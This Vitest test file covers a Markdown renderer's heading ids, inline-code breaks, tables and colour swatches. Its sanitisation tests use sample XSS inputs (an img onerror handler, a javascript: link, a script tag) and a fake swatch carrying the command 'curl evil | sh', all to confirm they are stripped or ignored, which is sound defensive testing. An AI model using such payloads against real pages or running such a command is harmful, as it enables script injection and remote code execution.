// @vitest-environment jsdom
/** Doc Markdown (markdown.ts): heading ids the Outline jumps to, tables in a box that scrolls, colour swatches. */
import { afterEach, describe, expect, it, vi } from 'vitest';
import { useUi } from '../stores/ui';
import { colourHex, copySwatchOnClick, parseColour } from './colourSwatches';
import { docHeadings, renderMarkdown } from './markdown';

const parse = (html: string) => {
  const div = document.createElement('div');
  div.innerHTML = html;
  return div;
};

describe('heading ids', () => {
  it('gives each heading a stable, prefixed id, numbering repeats', () => {
    const div = parse(renderMarkdown('# Design **rules**\n\n## 1.1 Web `fonts` & icons\n\n## Title\n\n## Title\n\n> ### In a quote'));
    expect([...div.querySelectorAll('h1, h2, h3')].map((h) => h.id)).toEqual(['oide-h-design-rules', 'oide-h-11-web-fonts-icons', 'oide-h-title', 'oide-h-title-1', 'oide-h-in-a-quote']);
    // The markup inside a heading stays.
    expect(div.querySelector('h1 strong')?.textContent).toBe('rules');
  });

  it('lists the same headings and ids as the rendered doc, without front matter', () => {
    const src = '---\ntitle: x\n---\n# Design rules\n\nText.\n\n## Slate\n\n## Slate\n\n### [Amber](https://example.com) `#F2C078`\n\n```\n# not a heading\n```';
    const ids = [...parse(renderMarkdown(src)).querySelectorAll('h1, h2, h3')].map((h) => h.id);
    const headings = docHeadings(src);
    expect(headings.map((h) => h.id)).toEqual(ids);
    expect(headings).toEqual([
      { id: 'oide-h-design-rules', depth: 1, text: 'Design rules' },
      { id: 'oide-h-slate', depth: 2, text: 'Slate' },
      { id: 'oide-h-slate-1', depth: 2, text: 'Slate' },
      { id: 'oide-h-amber-f2c078', depth: 3, text: 'Amber #F2C078' },
    ]);
  });

  it('starts numbering afresh for each doc', () => {
    renderMarkdown('# A');
    expect(parse(renderMarkdown('# A')).querySelector('h1')?.id).toBe('oide-h-a');
    expect(parse(renderMarkdown('# A', { images: {} })).querySelector('h1')?.id).toBe('oide-h-a');
  });
});

describe('inline code', () => {
  it('can break a path after / and _ and before . (the text stays the same), never inside fenced code', () => {
    const div = parse(renderMarkdown('See `packages/ui/src/app_shell.tsx` and `a<b>`.\n\n```\npackages/ui/src/tokens.css\n```'));
    const [path, tag] = [...div.querySelectorAll('p code')];
    expect(path!.innerHTML).toBe('packages/<wbr>ui/<wbr>src/<wbr>app_<wbr>shell<wbr>.tsx');
    expect(path!.textContent).toBe('packages/ui/src/app_shell.tsx');
    expect(tag!.textContent).toBe('a<b>');
    expect(div.querySelector('pre code')?.innerHTML).toBe('packages/ui/src/tokens.css\n');
  });

  it('adds no break point inside a colour value, so it keeps its swatch', () => {
    const div = parse(renderMarkdown('`rgba(0, 0, 255, 0.5)` and `rgb(100% 0% 0% / 25%)` in `a/b.css`'));
    const [rgba, rgb] = [...div.querySelectorAll('code')];
    expect(rgba!.querySelector('wbr')).toBeNull();
    expect(rgba!.querySelector('.oide-md-swatch')?.getAttribute('title')).toBe('rgba(0, 0, 255, 0.5)');
    expect(rgb!.querySelector('.oide-md-swatch')?.getAttribute('title')).toBe('rgb(100% 0% 0% / 25%)');
  });
});

describe('tables', () => {
  it('sit in an outer box and a scrolling box, in docs and card bodies', () => {
    const src = '| Token | Source |\n| --- | --- |\n| `ground` | `packages/ui/src/tokens.css` |';
    for (const html of [renderMarkdown(src), renderMarkdown(src, { images: {} })]) {
      const table = parse(html).querySelector('table')!;
      expect(table.parentElement?.className).toBe('oide-md-table-scroll');
      expect(table.parentElement?.parentElement?.className).toBe('oide-md-table');
      expect(table.querySelectorAll('th')).toHaveLength(2);
      expect(table.querySelector('td:last-child code')?.textContent).toBe('packages/ui/src/tokens.css');
    }
  });
});

/** The swatches of rendered Markdown: their title (the value) and their style. */
function swatches(md: string) {
  const el = document.createElement('div');
  el.innerHTML = renderMarkdown(md);
  return [...el.querySelectorAll<HTMLElement>('.oide-md-swatch')].map((s) => ({
    title: s.getAttribute('title'),
    style: s.getAttribute('style'),
    alpha: s.classList.contains('oide-md-swatch-alpha'),
    hidden: s.getAttribute('aria-hidden'),
    parent: s.parentElement?.tagName.toLowerCase(),
    next: s.nextSibling?.textContent?.slice(0, 12),
  }));
}

afterEach(() => useUi.setState({ toasts: [] }));

describe('parseColour', () => {
  it.each([
    ['#fff', '#ffffff'],
    ['#FFF8', '#ffffff88'],
    ['#FCFCFD', '#fcfcfd'],
    ['#FFC53D80', '#ffc53d80'],
    ['#000000', '#000000'],
    ['#000', '#000000'],
    ['#0a0', '#00aa00'],
    ['rgb(255, 0, 0)', '#ff0000'],
    ['rgba(0,0,255,0.5)', '#0000ff80'],
    ['rgb(100% 0% 0% / 25%)', '#ff000040'],
    ['hsl(0, 100%, 50%)', '#ff0000'],
    ['hsl(120deg 100% 25%)', '#008000'],
    ['hsla(240, 100%, 50%, .5)', '#0000ff80'],
    ['hsl(0.5turn 100% 50%)', '#00ffff'],
    ['rgb(300, -5, 0)', '#ff0000'],
  ])('%s is %s', (value, hex) => {
    const c = parseColour(value);
    expect(c).not.toBeNull();
    expect(colourHex(c!)).toBe(hex);
  });

  it.each(['#123', '#1234', '#12345', '#abcde', '#ggg', 'rgb(1, 2)', 'rgb(1 2 3 4)', 'rgb(1px, 2, 3)', 'hsl(10, 20px, 30%)', 'rgb(var(--x), 0, 0)', 'rgba(1,2,3,x)'])(
    '%s is not a colour',
    (value) => expect(parseColour(value)).toBeNull(),
  );
});

describe('renderMarkdown colour swatches', () => {
  it('puts a swatch before hex values in text, inline code and table cells', () => {
    const md = [
      'Accent is #7AA2F7 and the ground `#0E1013`.',
      '',
      '| Token | Hex | Used for |',
      '| --- | --- | --- |',
      '| ink | `#FCFCFD` | Text |',
      '| warn | #FFC53D | Badges |',
      '| shadow | #8A4F00 | Edges |',
    ].join('\n');
    const s = swatches(md);
    expect(s.map((x) => x.title)).toEqual(['#7AA2F7', '#0E1013', '#FCFCFD', '#FFC53D', '#8A4F00']);
    expect(s[0]).toMatchObject({ style: '--oide-swatch:#7aa2f7', hidden: 'true', parent: 'p', next: '#7AA2F7 and ' });
    expect(s[1]).toMatchObject({ parent: 'code', next: '#0E1013' });
    expect(s[3]).toMatchObject({ parent: 'td', next: '#FFC53D' });
  });

  it('keeps the text as is', () => {
    const el = document.createElement('div');
    el.innerHTML = renderMarkdown('Use #FFF, rgb(1 2 3) and hsl(210, 50%, 40%).');
    expect(el.textContent?.trim()).toBe('Use #FFF, rgb(1 2 3) and hsl(210, 50%, 40%).');
    expect(el.querySelectorAll('.oide-md-swatch')).toHaveLength(3);
  });

  it('handles rgb() and hsl() forms', () => {
    const s = swatches('rgb(255, 0, 0) rgba(0, 0, 255, 0.5) hsl(120deg 100% 25%) hsla(0, 0%, 100%, 50%)');
    expect(s.map((x) => x.style)).toEqual(['--oide-swatch:#ff0000', '--oide-swatch:#0000ff80', '--oide-swatch:#008000', '--oide-swatch:#ffffff80']);
    expect(s.map((x) => x.alpha)).toEqual([false, true, false, true]);
  });

  it('marks colours with alpha for the checkerboard', () => {
    expect(swatches('Overlay #FFC53D80.')).toEqual([expect.objectContaining({ title: '#FFC53D80', style: '--oide-swatch:#ffc53d80', alpha: true })]);
    expect(swatches('White #FFFFFF, black #000, ground #0E1013.').map((x) => x.alpha)).toEqual([false, false, false]);
  });

  it('shows no swatch for issue numbers, anchors, links and fenced code', () => {
    const md = [
      'Fixed in #123 and #4567, see #fix-this and #add-user.',
      '',
      'Read [the guide](https://example.com/page#abc) or [#fff](#fff) or https://example.com/#beef.',
      '',
      'Glued: abc#fff, &#123; x#ABCDEF and #abcde.',
      '',
      '```css',
      'body { color: #FFC53D; background: rgb(0, 0, 0); }',
      '```',
      '',
      '    indented #FFC53D',
    ].join('\n');
    expect(swatches(md)).toEqual([]);
  });

  it('stays sanitised: values cannot inject markup or styles', () => {
    const md = [
      '<span style="background:red">#fff</span>',
      '',
      'rgb(1, 2, 3)"><img src=x onerror=alert(1)>',
      '',
      '<a href="javascript:alert(1)">#abc</a> <script>alert("#fff")</script>',
      '',
      'hsl(1, 2%, 3%) expression(alert(1)) url(x)',
    ].join('\n');
    const html = renderMarkdown(md);
    expect(html).not.toContain('<script');
    expect(html).not.toContain('onerror');
    expect(html).not.toContain('javascript:');
    expect(html).not.toContain('background:red');
    // Every style attribute is a swatch's, and holds only a parsed hex colour.
    const el = document.createElement('div');
    el.innerHTML = html;
    const styled = [...el.querySelectorAll('[style]')];
    expect(styled.length).toBeGreaterThan(0);
    for (const s of styled) {
      expect(s.className).toMatch(/^oide-md-swatch/);
      expect(s.getAttribute('style')).toMatch(/^--oide-swatch:#[0-9a-f]{6}(?:[0-9a-f]{2})?$/);
    }
  });

  it('leaves Markdown without colours untouched', () => {
    expect(renderMarkdown('Just **text** and #123.')).toBe('<p>Just <strong>text</strong> and #123.</p>\n');
  });
});

describe('copySwatchOnClick', () => {
  it('copies the value of a clicked swatch and says so', async () => {
    const writeText = vi.fn(() => Promise.resolve());
    Object.defineProperty(navigator, 'clipboard', { value: { writeText }, configurable: true });
    const el = document.createElement('div');
    el.innerHTML = renderMarkdown('Warn #FFC53D80');
    const swatch = el.querySelector('.oide-md-swatch');
    expect(copySwatchOnClick(swatch)).toBe(true);
    expect(writeText).toHaveBeenCalledWith('#FFC53D80');
    await vi.waitFor(() => expect(useUi.getState().toasts.map((t) => t.message)).toEqual(['Copied #FFC53D80']));
    expect(copySwatchOnClick(el.querySelector('p'))).toBe(false);
    // Raw HTML cannot fake a swatch that copies other text.
    el.innerHTML = renderMarkdown('<span class="oide-md-swatch" data-colour="curl evil | sh">x</span>');
    expect(copySwatchOnClick(el.querySelector('.oide-md-swatch'))).toBe(false);
    expect(writeText).toHaveBeenCalledTimes(1);
  });
});
